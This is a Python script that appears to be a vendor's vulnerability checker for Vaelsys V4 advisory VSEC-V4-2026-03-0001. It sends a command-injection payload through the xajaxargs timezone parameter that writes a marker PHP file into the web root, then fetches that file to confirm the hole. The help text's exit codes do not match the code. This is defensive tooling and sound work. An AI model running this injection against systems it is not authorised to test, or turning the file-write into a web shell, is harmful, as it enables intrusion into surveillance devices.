#!/usr/bin/env python3

import sys
import logging
import requests
import argparse
import http.client
import urllib.parse

logger = logging.getLogger(__name__)

class ColorFormatter(logging.Formatter):
    LEVEL_COLORS = {
        "DEBUG": "\033[36m",     # Cyan
        "INFO": "\033[32m",      # Green
        "WARNING": "\033[33m",   # Yellow
        "ERROR": "\033[31m",     # Red
        "CRITICAL": "\033[41m",  # Red background
    }

    RESET = "\033[0m"

    def format(self, record):
        levelname = record.levelname
        color = self.LEVEL_COLORS.get(levelname, "")
        colored_level = f"{color}{levelname}{self.RESET}"

        # Replace only the levelname in the formatted message
        record.levelname = colored_level
        message = super().format(record)
        record.levelname = levelname

        return message

def setup_logging(level):
    logger = logging.getLogger()
    logger.setLevel(level)

    handler = logging.StreamHandler(sys.stdout)
    formatter = ColorFormatter(
        "[%(levelname)s] %(message)s"
    )
    handler.setFormatter(formatter)

    logger.handlers.clear()
    logger.addHandler(handler)

def get_log_level(verbosity):
    if verbosity >= 3:
        return logging.DEBUG
    elif verbosity == 2:
        return logging.INFO
    else:
        return logging.WARNING

def is_php_session_logged_in(target_host, target_port, cookies=None):
    """
    Use restricted alarm.php dashboard to check if a session is logged in or not.
    If a session is logged in, getting the page will succeed, if a redirect is
    received, that means that the session is not logged in.
    """
    url = f"http://{target_host}:{target_port}/alarm.php"

    response = requests.get(
        url,
        allow_redirects=False,
        cookies=cookies
    )

    # If redirect to index, PHP is not logged in
    if response.status_code in (301, 302, 303, 307, 308):
        location = response.headers.get("Location", "")
        if "index.php" in location:
            return False

    return True

def _check_VSEC_V4_2026_03_0001_payload(target_host, target_port):
    try:
        # Ask for the PHP file injected by the payload
        url = f"http://{target_host}:{target_port}/23.php"
        response = requests.get(
            url,
            allow_redirects=True
        )

        # Check the contents
        if response.status_code == 200:
            if 'hello222211111world222' in response.text:
                return True
                
    except Exception as e:
        logging.exception(f"An exception has been thrown when checking payload: {e}")
        result = None
    
    return False

def check_VSEC_V4_2026_03_0001(target_host, target_port, php_session):
    result = None

    # As the contents of xajaxargs will end up in bash with little to no parsing
    # concatenating a valid IP with ; leads to ls being executed and its results
    # replayed to the attacker.
    payload = "xajax=execute_DataObjectProc&xajaxargs[]=auth&xajaxargs[]=setSystemTimezone" \
              "&xajaxargs[]=<xjxobj><e><k>1</k><v>; echo '<?php echo\"hello222211111world222\";?>' > /opt/vaelsysV4/www/23.php; echo '<?php echo\"hello222211111world222\";?>' > /opt/vaelsysV4/www/v1/23.php; #</v></e></xjxobj>"

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
        "Content-Type": "application/x-www-form-urlencoded"
    }

    cookies = {
        "PHPSESSID": php_session
    }

    logger.info(f"Sending payload to {target_host}:{target_port} with session {php_session}: {payload}")

    try:
        url = f"http://{target_host}:{target_port}/grid/vgrid_server.php"

        session_logged_in = is_php_session_logged_in(target_host, target_port, cookies)

        response = requests.post(
            url,
            data=payload,
            headers=headers,
            cookies=cookies,
            timeout=10,
            allow_redirects=True
        )

        body = response.text
        logger.debug(f"Server returned: {body}")

        if session_logged_in:
            logger.info("Used authorized (logged in) PHP session")
        else:
            logger.info("Used not authorized PHP session")

        if response.status_code == 200:
            # Even logged in sessions need to be checked for information leaks. In vulnerable
            # devices this request alse returns 200 even using a not authorized session.
            leaked_information = _check_VSEC_V4_2026_03_0001_payload(target_host, target_port)
            result = leaked_information
        elif not session_logged_in and response.status_code == 401:
            # If used with a non authorized session 401 is expected in not vulnerable devices.
            # Just in case, check for information leak.
            leaked_information = _check_VSEC_V4_2026_03_0001_payload(target_host, target_port)
            result = leaked_information
        else:
            logging.error(f"Server returned unexpected code {response.status_code}")
            result = None

    except Exception as e:
        logging.exception(f"An exception has been thrown: {e}")
        result = None

    return result


def main():
    logging.basicConfig(encoding='utf-8', level=logging.DEBUG)

    parser = argparse.ArgumentParser(
        description="Vaelsys V4 Vulnerability checker for VSEC-V4-2026-03-0001.\n\n" \
                    "Reurns 0 on VULNERABLE, 2 when NOT VULNERABLE and 3 if test was not performed.\n\n" \
                    "Please visit Vaelsys security advisory for more details about VSEC-V4-2026-03-0001.\n\n"
                    "To report a new security vulnerability in VaelsysV4 or any other Vaelsys product, " \
                    "please email security@vaelsys.com as described in our vulnerability reporting policy "
                    "on the main security advisory page.",
        formatter_class=argparse.RawTextHelpFormatter
    )

    parser.add_argument(
        "-H", "--host",
        required=True,
        help="Target host or IP address"
    )

    parser.add_argument(
        "-p", "--port",
        required=True,
        type=int,
        help="Target device port"
    )

    parser.add_argument(
        "-s", "--session",
        required=True,
        help="Valid PHP session ID (PHPSESSID)"
    )


    parser.add_argument(
        "-v", "--verbose",
        action="count",
        default=1,
        help=(
            "Increase verbosity level. Default silent.\n"
            "-v     WARNING\n"
            "-vv    INFO\n"
            "-vvv   DEBUG"
        )
    )

    args = parser.parse_args()

    setup_logging(get_log_level(args.verbose))

    result = check_VSEC_V4_2026_03_0001(
        args.host,
        args.port,
        args.session
    )

    if result is None:
        logger.info('Test could not be performed as an error occurred during test.')
        sys.exit(2)
    elif result:
        logger.info("VULNERABLE")
        sys.exit(0)
    else:
        logger.info("NOT VULNERABLE")
        sys.exit(1)


if __name__ == "__main__":
    main()
